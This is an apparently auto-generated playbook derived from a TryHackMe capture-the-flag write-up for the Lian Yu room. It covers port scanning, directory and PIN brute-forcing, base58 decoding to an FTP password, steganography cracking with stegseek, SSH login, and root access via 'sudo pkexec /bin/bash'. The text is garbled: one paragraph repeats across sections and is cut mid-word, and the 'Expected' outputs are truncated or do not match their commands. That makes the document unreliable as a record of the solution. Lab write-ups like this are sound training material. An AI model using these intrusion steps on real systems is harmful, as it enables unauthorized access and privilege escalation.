# lianyu

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A9FE147D9EC73AD4`
> Repository: migueltc13/TryHackMe
> Original path: write-ups/level8/Lian Yu/README.md
> Source: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level8/Lian%20Yu/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Found /island (301) Code word: vigilante A hint says that the hidden directory is a 4 digit pin. Let's generate it with this shell code: And try it on previous directory found: Success we found it! Found /island/2100 (301) Following the hint again we found that the .ticket is a expension for a hidden file! Extension: .ticket Let's use gobuster again now with extension .ticket enabled: Found: http://$IP/island/2100/green_arrow.ticket [ Nice reference to Oliver Queen :) ] green_arrow.ticket Looks like base64, but actually it's base58. (Used this https://www.dcode.fr/cipher-identifier to find enconding) FTP password: <REDACTED_SECRET> Found the ftp password!

## Concept

Found /island (301) Code word: vigilante A hint says that the hidden directory is a 4 digit pin. Let's generate it with this shell code: And try it on previous directory found: Success we found it! Found /island/2100 (301) Following the hint again we found that the .ticket is a expension for a hidden file! Extension: .ticket Let's use gobuster again now with extension .ticket enabled: Found: http://$IP/island/2100/green_arrow.ticket [ Nice reference to Oliver Queen :) ] green_arrow.ticket Looks like base64, but actually it's base58. (Used this https://www.dcode.fr/cipher-identifier to find enconding) FTP password: <REDACTED_SECRET> Found the ftp password!

## Objective

Reproduce the documented solution for lianyu and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- rustscan + nmap
- gobuster
- gobuster (command 2)
- gobuster (command 3)

## Tools

nmap, gobuster, dirb, file, dcode

## Phases

### recon: rustscan + nmap

Perform the documented rustscan + nmap step.

```bash
rustscan -a $IP -- -A -sC -sV -T4
```

**Expected:** .----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'

...

Open {target_ip}:21
Open {target_ip}:22
Open {target_ip}:80
Open {target_ip}:111
Open {target_ip}:54122

...

PORT      STATE SERVICE REASON  VERSION
21/tcp    open  ftp     syn-ack vsftpd 3.0.2
22/tcp    open  ssh     syn-ack OpenSSH 6.7p1 Debian 5+deb8u8 (protocol 2.0)
| ssh-hostkey: 
|   1024 56:50:bd:11:ef:d4:ac:56:32:c3:ee:73:3e:de:87:f4 (DSA)
| ssh-dss AAAAB3NzaC1kc3MAAACBAOZ67Cx0AtDwHfVa7iZw6O6htGa3GHwfRFSIUYW64PLpGRAdQ734COrod9T+pyjAdKscqLbUAM7xhSFpHFFGM7NuOwV+d35X8CTUM882eJX+t3vhEg9d7ckCzNuPnQSpeUpLuistGpaP0HqWTYjEncvDC0XMYByf7gbqWWU2pe9HAAAAFQDWZIJ944u1Lf3PqYCVsW48Gm9qCQAAAIBfWJeKF4FWRqZzPzquCMl6Zs/y8od6NhVfJyWfi8APYVzR0FR05YCdS2OY4C54/tI5s6i4Tfpah2k+fnkLzX74fONcAEqseZDOffn5bxS+nJtCWpahpMdkDzz692P6ffDjlSDLNAPn0mrJuUxBFw52Rv+hNBPR7SKclKO

### analysis: gobuster

Found /island (301) Code word: vigilante A hint says that the hidden directory is a 4 digit pin. Let's generate it with this shell code: And try it on previous directory found: Success we found it! Found /island/2100 (301) Following the hint again we found that the .ticket is a expension for a hidden file! Extension: .ticket Let's use gobuster again now with extension .ticket enabled: Found: http://$IP/island/2100/green_arrow.ticket [ Nice reference to Oliver Queen :) ] green_arrow.ticket Looks

```bash
gobuster -u $IP -w /opt/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Expected:** =====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/
[+] Threads      : 10
[+] Wordlist     : /opt/wordlists/dirb/big.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/10/04 00:53:16 Starting gobuster
=====================================================
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/island (Status: 301)
/server-status (Status: 403)
=====================================================
2023/10/04 00:58:01 Finished
=====================================================
...
=====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/island/
[+] Threads      : 10
[+] Wordlist     : digits.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/10/04 01:24:20 Starting gobuster
========

### analysis: gobuster (command 2)

Found /island (301) Code word: vigilante A hint says that the hidden directory is a 4 digit pin. Let's generate it with this shell code: And try it on previous directory found: Success we found it! Found /island/2100 (301) Following the hint again we found that the .ticket is a expension for a hidden file! Extension: .ticket Let's use gobuster again now with extension .ticket enabled: Found: http://$IP/island/2100/green_arrow.ticket [ Nice reference to Oliver Queen :) ] green_arrow.ticket Looks

Documented artifact:

 

 Ohhh Noo, Don't Talk............... 

 I wasn't Expecting You at this Moment. I will meet you there 

You should find a way to  Lian_Yu as we are planed. The Code Word is:  vigilante

**Expected:** =====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/
[+] Threads      : 10
[+] Wordlist     : /opt/wordlists/dirb/big.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/10/04 00:53:16 Starting gobuster
=====================================================
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/island (Status: 301)
/server-status (Status: 403)
=====================================================
2023/10/04 00:58:01 Finished
=====================================================
...
=====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/island/
[+] Threads      : 10
[+] Wordlist     : digits.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/10/04 01:24:20 Starting gobuster
========

### analysis: gobuster (command 3)

Found /island (301) Code word: vigilante A hint says that the hidden directory is a 4 digit pin. Let's generate it with this shell code: And try it on previous directory found: Success we found it! Found /island/2100 (301) Following the hint again we found that the .ticket is a expension for a hidden file! Extension: .ticket Let's use gobuster again now with extension .ticket enabled: Found: http://$IP/island/2100/green_arrow.ticket [ Nice reference to Oliver Queen :) ] green_arrow.ticket Looks

```bash
for i in {0..9999}; do
    printf "%04d\n" "$i"
done > digits.txt
```

**Expected:** =====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/
[+] Threads      : 10
[+] Wordlist     : /opt/wordlists/dirb/big.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/10/04 00:53:16 Starting gobuster
=====================================================
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/island (Status: 301)
/server-status (Status: 403)
=====================================================
2023/10/04 00:58:01 Finished
=====================================================
...
=====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/island/
[+] Threads      : 10
[+] Wordlist     : digits.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/10/04 01:24:20 Starting gobuster
========

### analysis: ftp

With the code word found previously we have all we need to login in ftp:

**Expected:** $ ftp $IP
Connected to {target_ip}.
220 (vsFTPd 3.0.2)
Name ({target_ip}:z0d1ac): vigilante
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls -al
229 Entering Extended Passive Mode (|||39647|).
150 Here comes the directory listing.
drwxr-xr-x    2 1001     1001         4096 May 05  2020 .
drwxr-xr-x    4 0        0            4096 May 01  2020 ..
-rw-------    1 1001     1001           44 May 01  2020 .bash_history
-rw-r--r--    1 1001     1001          220 May 01  2020 .bash_logout
-rw-r--r--    1 1001     1001         3515 May 01  2020 .bashrc
-rw-r--r--    1 0        0            2483 May 01  2020 .other_user
-rw-r--r--    1 1001     1001          675 May 01  2020 .profile
-rw-r--r--    1 0        0          511720 May 01  2020 Leave_me_alone.png
-rw-r--r--    1 0        0          549924 May 05  2020 Queen's_Gambit.png
-rw-r--r--    1 0        0          191026 May 01  2020 aa.jpg
226 Direc

### analysis: File searching

Interesting files: .bash_history .other_user Looking for hidden data... Found it using stegseek passwd.txt shado Found the ssh password!

Documented artifact:
Slade Wilson was 16 years old when he enlisted in the United States Army, having lied about his age. After serving a stint in Korea, he was later assigned to Camp Washington where he had been promoted to the rank of major. In the early 1960s, he met Captain Adeline Kane, who was tasked with training young soldiers in new fighting techniques in anticipation of brewing troubles taking place in Vietnam. Kane was amazed at how skilled Slade was and how quickly he adapted to modern conventions of warfare. She immediately fell in love with him and realized that he was without a doubt the most able-bodied combatant that she had ever encountered. She offered to privately train Slade in guerrilla warfare. In less than a year, Slade mastered every fighting form presented to him and was soon promoted to the rank of lieutenant colonel. Six months later, Adeline and he were married and she became pregnant with their first child. The war in Vietnam began to escalate and Slade was shipped overseas. In the war, his unit massacred a village, an event which sickened him. He was also rescued by SAS member Wintergreen, to whom he would later return the favor.

Chosen for a secret experiment, the Army

**Expected:** Sorry I couldn't Help Other user Might help
...
$stegseek aa.jpg /opt/wordlists/rockyou.txt 
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "password"
[i] Original filename: "ss.zip".
[i] Extracting to "aa.jpg.out".
...
M3tahuman

### analysis: File searching (command 2)

Interesting files: .bash_history .other_user Looking for hidden data... Found it using stegseek passwd.txt shado Found the ssh password!

```bash
unzip aa.jpg.out
Archive:  aa.jpg.out
  inflating: passwd.txt
  inflating: shado
```

**Expected:** Sorry I couldn't Help Other user Might help
...
$stegseek aa.jpg /opt/wordlists/rockyou.txt 
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "password"
[i] Original filename: "ss.zip".
[i] Extracting to "aa.jpg.out".
...
M3tahuman

### analysis: File searching (command 3)

Interesting files: .bash_history .other_user Looking for hidden data... Found it using stegseek passwd.txt shado Found the ssh password!

Documented artifact:
This is your visa to Land on Lian_Yu # Just for Fun ***

a small Note about it

Having spent years on the island, Oliver learned how to be resourceful and 
set booby traps all over the island in the common event he ran into dangerous
people. The island is also home to many animals, including pheasants,
wild pigs and wolves.

**Expected:** Sorry I couldn't Help Other user Might help
...
$stegseek aa.jpg /opt/wordlists/rockyou.txt 
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "password"
[i] Original filename: "ss.zip".
[i] Extracting to "aa.jpg.out".
...
M3tahuman

### analysis: ssh

Thanks to the .other_user file we assume that the username is slade:

```bash
ssh slade@{target_ip}
slade@{target_ip}'s password:
			      Way To SSH...
			  Loading.........Done..
		   Connecting To Lian_Yu  Happy Hacking

██╗    ██╗███████╗██╗      ██████╗ ██████╗ ███╗   ███╗███████╗██████╗
██║    ██║██╔════╝██║     ██╔════╝██╔═══██╗████╗ ████║██╔════╝╚════██╗
██║ █╗ ██║█████╗  ██║     ██║     ██║   ██║██╔████╔██║█████╗   █████╔╝
██║███╗██║██╔══╝  ██║     ██║     ██║   ██║██║╚██╔╝██║██╔══╝  ██╔═══╝
╚███╔███╔╝███████╗███████╗╚██████╗╚██████╔╝██║ ╚═╝ ██║███████╗███████╗
 ╚══╝╚══╝ ╚══════╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝     ╚═╝╚══════╝╚══════╝

	██╗     ██╗ █████╗ ███╗   ██╗     ██╗   ██╗██╗   ██╗
	██║     ██║██╔══██╗████╗  ██║     ╚██╗ ██╔╝██║   ██║
	██║     ██║███████║██╔██╗ ██║      ╚████╔╝ ██║   ██║
	██║     ██║██╔══██║██║╚██╗██║       ╚██╔╝  ██║   ██║
	███████╗██║██║  ██║██║ ╚████║███████╗██║   ╚██████╔╝
	╚══════╝╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝╚══════╝╚═╝    ╚═════╝  #

slade@LianYu:~$
```

### flag_recovery: User flag

user.txt

Documented artifact:
<REDACTED_FLAG>
			--Felicity Smoak

### flag_recovery: Root flag

Okay Found it: /usr/src/Secret_Mission Secret_Mission Anyway let's go find some sudo powers :) We can run pkexec with sudo: root.txt

```bash
cat .Important
What are you  Looking for ?

root Privileges ?

try to find Secret_Mission
```

**Expected:** User slade may run the following commands on LianYu:
    (root) PASSWD: <REDACTED_SECRET>
...
$ sudo pkexec /bin/bash
# id
uid=0(root) gid=0(root) groups=0(root)

### flag_recovery: Root flag (command 2)

Okay Found it: /usr/src/Secret_Mission Secret_Mission Anyway let's go find some sudo powers :) We can run pkexec with sudo: root.txt

```bash
find / -name Secret_Mission 2>/dev/null
```

**Expected:** User slade may run the following commands on LianYu:
    (root) PASSWD: <REDACTED_SECRET>
...
$ sudo pkexec /bin/bash
# id
uid=0(root) gid=0(root) groups=0(root)

## Source

- Repository: `migueltc13/TryHackMe`
- Path: `write-ups/level8/Lian Yu/README.md`
- Commit: `8fb919cacbb383a53c34f8f3dc20c5e82af2760a`
- URL: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level8/Lian%20Yu/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
